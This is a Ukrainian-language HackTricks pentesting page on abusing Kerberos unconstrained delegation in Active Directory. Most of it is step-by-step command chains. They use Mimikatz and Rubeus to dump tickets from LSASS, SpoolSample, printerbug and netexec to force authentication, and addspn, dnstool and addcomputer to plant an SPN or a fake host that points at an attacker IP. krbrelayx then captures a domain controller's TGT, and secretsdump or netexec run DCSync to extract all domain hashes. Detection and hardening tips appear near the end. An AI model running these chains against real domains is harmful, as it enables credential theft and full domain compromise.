# <span class="translation-source-anchor" id="unconstrained-delegation"></span>Необмежене делегування

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="unconstrained-delegation-1"></span>Необмежене делегування

Це функція, яку адміністратор домену може ввімкнути для будь-якого об’єкта **комп’ютера** у домені. Тоді щоразу, коли **користувач входить у систему** на комп’ютері, **копія TGT** цього користувача буде **надіслана в складі TGS** , наданого контролером домену, **і збережена в пам’яті LSASS**. Отже, якщо ви маєте права адміністратора на комп’ютері, то зможете **витягти квитки та видати себе за користувачів** на будь-якому комп’ютері.

Отже, якщо адміністратор домену увійде на комп’ютер, де ввімкнено функцію «Необмежене делегування», а ви маєте права локального адміністратора на цьому комп’ютері, то зможете витягти квиток і видавати себе за адміністратора домену будь-де (підвищення привілеїв у домені).

Знайти об’єкти комп’ютерів із цим атрибутом можна, **перевіривши, чи містить атрибут** [userAccountControl](<https://msdn.microsoft.com/en-us/library/ms680832(v=vs.85).aspx>) значення [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>). Це можна зробити за допомогою LDAP-фільтра ‘(userAccountControl:1.2.840.113556.1.4.803:=524288)’, саме так і працює powerview:

```bash
# List unconstrained computers
## Powerview
## A DCs always appear and might be useful to attack a DC from another compromised DC from a different domain (coercing the other DC to authenticate to it)
Get-DomainComputer –Unconstrained –Properties name
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)'

## ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" --attributes samaccountname,dnshostname,operatingsystem

# Export tickets with Mimikatz
## Access LSASS memory
privilege::debug
sekurlsa::tickets /export #Recommended way
kerberos::list /export #Another way

# Monitor logins and export new tickets
## Doens't access LSASS memory directly, but uses Windows APIs
Rubeus.exe dump
Rubeus.exe monitor /interval:10 [/filteruser:<username>] #Check every 10s for new TGTs
```

Завантажте квиток адміністратора (або користувача-жертви) у пам’ять за допомогою **Mimikatz** або **Rubeus для** [**передавання квитка**](pass-the-ticket.md).\
Детальніше: [https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)<sup>[[2]](#references)</sup>\
[**Докладніше про необмежене делегування на ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="force-authentication"></span>**Примусова автентифікація**

Якщо зловмиснику вдасться **скомпрометувати комп’ютер, на якому дозволено «Необмежене делегування»**, він зможе **обманом змусити** **сервер друку** **автоматично ввійти** на нього, **зберігши TGT** у пам’яті сервера.\
Після цього зловмисник зможе виконати **атаку Pass the Ticket, щоб видати себе за** обліковий запис комп’ютера сервера друку.

Щоб змусити сервер друку ввійти на будь-який комп’ютер, можна скористатися [**SpoolSample**](https://github.com/leechristensen/SpoolSample):

```bash
.\SpoolSample.exe <printmachine> <unconstrinedmachine>
```

Якщо TGT належить контролеру домену, можна виконати [**атаку DCSync**](acl-persistence-abuse/index.html#dcsync) й отримати всі хеші з контролера домену.\
[**Докладніше про цю атаку на ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)<sup>[[10]](#references)</sup>

Тут наведено інші способи **примусово ініціювати автентифікацію:**


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

Також підійде будь-який інший механізм примусу, який змушує жертву автентифікуватися за допомогою **Kerberos** на вашому вузлі з необмеженим делегуванням. У сучасних середовищах це часто означає заміну класичного сценарію PrinterBug на **PetitPotam**, **DFSCoerce**, **ShadowCoerce**, **MS-EVEN** або примус через **WebClient/WebDAV** — залежно від того, яка поверхня RPC доступна.

### <span class="translation-source-anchor" id="abusing-a-userservice-account-with-unconstrained-delegation"></span>Зловживання обліковим записом користувача/служби з необмеженим делегуванням

Необмежене делегування **не обмежується об’єктами комп’ютерів**. Для **облікового запису користувача/служби** також можна налаштувати атрибут `TRUSTED_FOR_DELEGATION`. У такому випадку потрібно, щоб обліковий запис отримував квитки служби Kerberos для **SPN, яким він володіє**.

Це відкриває два дуже поширені шляхи атаки:

1. Ви отримуєте пароль/хеш облікового запису **користувача** з необмеженим делегуванням, а потім **додаєте SPN** до цього самого облікового запису.
2. Обліковий запис уже має один або кілька SPN, але один із них указує на **застаріле/виведене з експлуатації ім’я вузла**; щоб перехопити потік автентифікації, достатньо відновити відсутній **запис DNS типу A** , не змінюючи набір SPN.<sup>[[8]](#references)</sup>

Мінімальний сценарій для Linux:

```bash
# 1) Find unconstrained-delegation users and their SPNs
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)' -Properties serviceprincipalname | ? {$_.serviceprincipalname}
findDelegation.py -target-domain <DOMAIN_FQDN> <DOMAIN>/<USER>:'<PASS>'

# 2) If needed, add a listener SPN to the compromised unconstrained user
python3 addspn.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -s 'HOST/kud-listener.<DOMAIN_FQDN>' --target-type samname <DC_IP>

# 3) Make the hostname resolve to your attacker box
python3 dnstool.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -r 'kud-listener.<DOMAIN_FQDN>' -a add -t A -d <ATTACKER_IP> <DC_IP>

# 4) Start krbrelayx with the unconstrained user's Kerberos material
#    For user accounts, the salt is usually UPPERCASE_REALM + samAccountName
python3 krbrelayx.py --krbsalt '<DOMAIN_FQDN_UPPERCASE>svc_kud' --krbpass '<PASS>' -dc-ip <DC_IP>

# 5) Coerce the DC/target server to authenticate to the SPN you own
python3 printerbug.py '<DOMAIN>/svc_kud:<PASS>'@<DC_FQDN> kud-listener.<DOMAIN_FQDN>
# Or swap the coercion primitive for PetitPotam / DFSCoerce / Coercer if needed

# 6) Reuse the captured ccache for DCSync or lateral movement
KRB5CCNAME=DC1\\$@<DOMAIN_FQDN>_krbtgt@<DOMAIN_FQDN>.ccache \
  secretsdump.py -k -no-pass -just-dc <DOMAIN_FQDN>/ -dc-ip <DC_IP>
```

Notes:

- Це особливо корисно, коли принципал із необмеженим делегуванням — це **обліковий запис служби** , а у вас є лише його облікові дані, але немає можливості виконувати код на приєднаному до домену вузлі.
- Якщо цільовий користувач уже має **застарілий SPN**, відновлення відповідного **запису DNS** може бути менш помітним, ніж додавання нового SPN до AD.
- У новітніх методах атак, орієнтованих на Linux, використовують `addspn.py`, `dnstool.py`, `krbrelayx.py` і один примітив для примусової автентифікації; для завершення ланцюжка не потрібно працювати на вузлі Windows.

### <span class="translation-source-anchor" id="abusing-unconstrained-delegation-with-an-attacker-created-computer"></span>Зловживання необмеженим делегуванням за допомогою створеного зловмисником комп’ютера

У сучасних доменах часто налаштовано `MachineAccountQuota > 0` (за замовчуванням — 10), що дає будь-якому автентифікованому принципалу змогу створювати до N об’єктів комп’ютерів. Якщо у вас також є привілей маркера `SeEnableDelegationPrivilege` (або еквівалентні права), можна налаштувати щойно створений комп’ютер як довірений для необмеженого делегування та збирати вхідні TGT від привілейованих систем.<sup>[[1]](#references)</sup>

Загальна схема:

1) Створіть комп’ютер, який контролюєте ви

```bash
# Impacket addcomputer.py (any authenticated user if MachineAccountQuota > 0)
addcomputer.py -computer-name <FAKEHOST> -computer-pass '<Strong.Passw0rd>' -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>'
```

2) Зробіть підроблене ім’я вузла доступним для розпізнавання в домені

```bash
# krbrelayx dnstool.py - add an A record for the host FQDN to point to your listener IP
python3 dnstool.py -u '<DOMAIN>\\<FAKEHOST>$' -p '<Strong.Passw0rd>' \
  --action add --record <FAKEHOST>.<DOMAIN_FQDN> --type A --data <ATTACKER_IP> \
  -dns-ip <DC_IP> <DC_FQDN>
```

3) Увімкніть необмежене делегування на комп’ютері під контролем зловмисника

```bash
# Requires SeEnableDelegationPrivilege (commonly held by domain admins or delegated admins)
# BloodyAD example
bloodyAD -d <DOMAIN_FQDN> -u <USER> -p '<PASS>' --host <DC_FQDN> add uac '<FAKEHOST>$' -f TRUSTED_FOR_DELEGATION
```

Чому це працює: за необмеженого делегування LSA на комп’ютері з увімкненим делегуванням кешує вхідні TGT. Якщо змусити контролер домену або привілейований сервер автентифікуватися на вашому підробленому вузлі, його машинний TGT буде збережено й його можна буде експортувати.

4) Запустіть krbrelayx у режимі експорту й підготуйте матеріали Kerberos

```bash
# Older labs often use RC4/NT hashes, but modern domains frequently negotiate AES for machine accounts.
# Prefer supplying the AES key directly, or derive it from the known password+salt if needed.
python3 krbrelayx.py --aesKey <AES256_KEY> -dc-ip <DC_IP>

# Alternative if you know the password and correct Kerberos salt:
python3 krbrelayx.py --krbpass '<Strong.Passw0rd>' --krbsalt '<CASE_SENSITIVE_SALT>' -dc-ip <DC_IP>
```

5) Примусьте контролер домену/сервери автентифікуватися на вашому підробленому вузлі

```bash
# netexec (CME fork) coerce_plus module supports multiple coercion vectors
# Common options: METHOD=PrinterBug|PetitPotam|DFSCoerce|MSEven
netexec smb <DC_FQDN> -u '<FAKEHOST>$' -p '<Strong.Passw0rd>' -M coerce_plus -o LISTENER=<FAKEHOST>.<DOMAIN_FQDN> METHOD=PrinterBug
```

Коли комп’ютер проходить автентифікацію, krbrelayx зберігає файли ccache, наприклад:

```
Got ticket for DC1$@DOMAIN.TLD [krbtgt@DOMAIN.TLD]
Saving ticket in DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache
```

6) Використайте перехоплений машинний TGT контролера домену для виконання DCSync

```bash
# Create a krb5.conf for the realm (netexec helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# Use the saved ccache to DCSync (netexec helper)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Alternatively with Impacket (Kerberos from ccache)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

Примітки та вимоги:

- `MachineAccountQuota > 0` дає змогу створювати об’єкти комп’ютерів без привілеїв; інакше потрібні відповідні явні права.
- Щоб установити для комп’ютера `TRUSTED_FOR_DELEGATION`, потрібен привілей `SeEnableDelegationPrivilege` (або права адміністратора домену).
- Переконайтеся, що ім’я вашого підробленого вузла розпізнається (запис DNS типу A), аби контролер домену міг звернутися до нього за повним доменним ім’ям.
- Для примусової автентифікації потрібен придатний вектор (PrinterBug/MS-RPRN, EFSRPC/PetitPotam, DFSCoerce, MS-EVEN тощо). Якщо можливо, вимкніть їх на контролерах домену.
- Якщо обліковий запис жертви позначено як **«Обліковий запис є конфіденційним і не може делегуватися»** або він є членом групи **Protected Users**, пересланий TGT не буде включено до квитка служби, тож цей ланцюжок не дасть змоги отримати повторно використовуваний TGT.<sup>[[9]](#references)</sup>
- Якщо на клієнті/сервері, що проходить автентифікацію, увімкнено **Credential Guard** , Windows блокує **необмежене делегування Kerberos**, через що з погляду оператора можуть не спрацювати навіть шляхи примусу, які за інших умов були б дійсними.

Ідеї щодо виявлення та посилення захисту:

- Створюйте сповіщення про події з ID 4741 (створено обліковий запис комп’ютера) та 4742/4738 (змінено обліковий запис комп’ютера/користувача), якщо встановлено UAC `TRUSTED_FOR_DELEGATION`.
- Відстежуйте незвичні додавання записів DNS типу A до зони домену.
- Стежте за сплесками подій 4768/4769 з неочікуваних вузлів, а також за автентифікацією на контролері домену з вузлів, що не є контролерами домену.
- Обмежте `SeEnableDelegationPrivilege` мінімальною кількістю облікових записів, за можливості встановіть `MachineAccountQuota=0` і вимкніть Print Spooler на контролерах домену. Увімкніть підписування LDAP і прив’язування до каналу.

### <span class="translation-source-anchor" id="mitigation"></span>Захист

- Обмежте входи DA/Admin для певних служб
- Для привілейованих облікових записів установіть параметр «Обліковий запис є конфіденційним і не може делегуватися».

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [HTB: Delegate — облікові дані SYSVOL → цільований Kerberoast → необмежене делегування → DCSync до DA](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)
- [2] [harmj0y – S4U2Pwnage](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)
- [3] [ired.team – компрометація домену через необмежене делегування](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)
- [4] [krbrelayx](https://github.com/dirkjanm/krbrelayx)
- [5] [Impacket addcomputer.py](https://github.com/fortra/impacket)
- [6] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [7] [netexec (форк CME)](https://github.com/Pennyw0rth/NetExec)
- [8] [Praetorian – необмежене делегування в Active Directory](https://www.praetorian.com/blog/unconstrained-delegation-active-directory/)
- [9] [Microsoft Learn – група безпеки Protected Users](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- [10] [ired.team – компрометація домену через сервер друку контролера домену та делегування Kerberos](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)

{{#include ../../banners/hacktricks-training.md}}
